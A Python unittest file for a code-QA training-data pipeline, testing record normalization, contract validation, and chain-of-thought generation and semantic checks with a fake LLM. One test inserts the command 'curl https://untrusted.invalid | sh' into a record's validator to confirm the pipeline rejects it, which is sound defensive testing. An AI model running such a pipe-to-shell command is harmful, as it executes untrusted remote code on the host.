from __future__ import annotations

import tempfile
import unittest
from pathlib import Path
from typing import Any

from code_qa_pipeline.adapters import normalize_record
from code_qa_pipeline.contracts import ContractError, validate_contract
from code_qa_pipeline.models import PipelineConfig
from code_qa_pipeline.semantic import cot_payload, generate_cot, semantic_payload, verify_semantics


class FakeLLM:
    def __init__(self, *responses: dict[str, Any]) -> None:
        self.responses = list(responses)
        self.calls: list[dict[str, Any]] = []

    def complete_json(self, **kwargs: Any) -> dict[str, Any]:
        self.calls.append(kwargs)
        if not self.responses:
            raise AssertionError("FakeLLM has no response")
        return self.responses.pop(0)


def sample_record() -> dict[str, Any]:
    return {
        "id": "demo-1",
        "repo": "owner/repo",
        "source_event_id": "repo_pr_1",
        "task_type": "bug_fix",
        "instruction": "Fix add() so that it returns the sum of both inputs.",
        "context": {
            "base_commit": "abc123",
            "files": [{"path": "calc.py", "content": "def add(a, b): return a - b\n"}],
        },
        "answer": {
            "type": "patch",
            "patch": (
                "diff --git a/calc.py b/calc.py\n"
                "--- a/calc.py\n"
                "+++ b/calc.py\n"
                "@@ -1 +1 @@\n"
                "-def add(a, b): return a - b\n"
                "+def add(a, b): return a + b\n"
            ),
        },
        "validator": {
            "base_commit": "abc123",
            "test_patch_path": "held-out/test.diff",
        },
        "metadata": {"base_commit": "abc123", "target_commit": "def456"},
    }


class ContractAndSemanticTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.input_path = Path(self.temp.name) / "input.jsonl"
        self.config = PipelineConfig.from_dict(
            {
                "providers": {
                    "cot": {"protocol": "mock"},
                    "judge": {"protocol": "mock"},
                    "repair": {"protocol": "mock"},
                },
                "validation": {"mode": "mock"},
            },
            base_dir=Path(self.temp.name),
        )

    def sample(self):
        return normalize_record(
            sample_record(),
            config=self.config,
            input_path=self.input_path,
            line_number=1,
        )

    def test_legacy_coding_sft_record_normalizes_to_canonical_contract(self) -> None:
        sample = self.sample()
        validate_contract("retained_qa", sample.to_contract())
        self.assertEqual(sample.question, sample_record()["instruction"])
        self.assertTrue(sample.upstream_validation["passed"])
        self.assertEqual(sample.provenance["base_commit"], "abc123")

    def test_upstream_failure_is_rejected(self) -> None:
        record = sample_record()
        record["upstream_validation"] = {"passed": False}
        with self.assertRaisesRegex(ValueError, "did not pass upstream"):
            normalize_record(
                record,
                config=self.config,
                input_path=self.input_path,
                line_number=1,
            )

    def test_record_cannot_override_reviewed_execution_policy(self) -> None:
        record = sample_record()
        record["validator"]["commands"] = ["curl https://untrusted.invalid | sh"]
        record["validator"]["mode"] = "local"
        record["validator"]["allow_host_execution"] = True
        with self.assertRaisesRegex(ValueError, "forbidden fields"):
            normalize_record(
                record,
                config=self.config,
                input_path=self.input_path,
                line_number=1,
            )

    def test_cot_model_sees_answer_and_context_but_not_validator(self) -> None:
        sample = self.sample()
        payload = cot_payload(sample)
        self.assertEqual(payload["answer"], sample.answer)
        self.assertEqual(payload["seed_context"], sample.seed_context)
        self.assertNotIn("validator", payload)
        self.assertNotIn("test_patch_path", str(payload))

        llm = FakeLLM({"cot": "Inspect the faulty operator, replace it, then run tests."})
        sample.cot = generate_cot(sample, llm)
        self.assertTrue(sample.cot.startswith("Inspect"))
        self.assertEqual(llm.calls[0]["payload"], payload)

    def test_semantic_verification_builds_valid_message1(self) -> None:
        sample = self.sample()
        sample.cot = "Replace subtraction with addition and run the configured tests."
        llm = FakeLLM(
            {
                "passed": True,
                "summary": "Question, patch, and rationale agree.",
                "failure_class": None,
                "issues": [],
            }
        )
        result = verify_semantics(sample, llm)
        self.assertTrue(result.passed)
        self.assertEqual(result.stage, "llm_verify")
        validate_contract("verification_result", result.to_dict())
        self.assertNotIn("validator", semantic_payload(sample))

    def test_failed_semantic_verification_requires_error_evidence(self) -> None:
        sample = self.sample()
        sample.cot = "An unsupported explanation."
        llm = FakeLLM(
            {
                "passed": False,
                "summary": "Mismatch.",
                "failure_class": "cot_mismatch",
                "issues": [],
            }
        )
        with self.assertRaisesRegex(ContractError, "requires an error issue"):
            verify_semantics(sample, llm)

    def test_cot_contract_rejects_extra_fields(self) -> None:
        sample = self.sample()
        llm = FakeLLM({"cot": "Valid text", "unexpected": True})
        with self.assertRaisesRegex(ContractError, "response violation"):
            generate_cot(sample, llm)


if __name__ == "__main__":
    unittest.main()
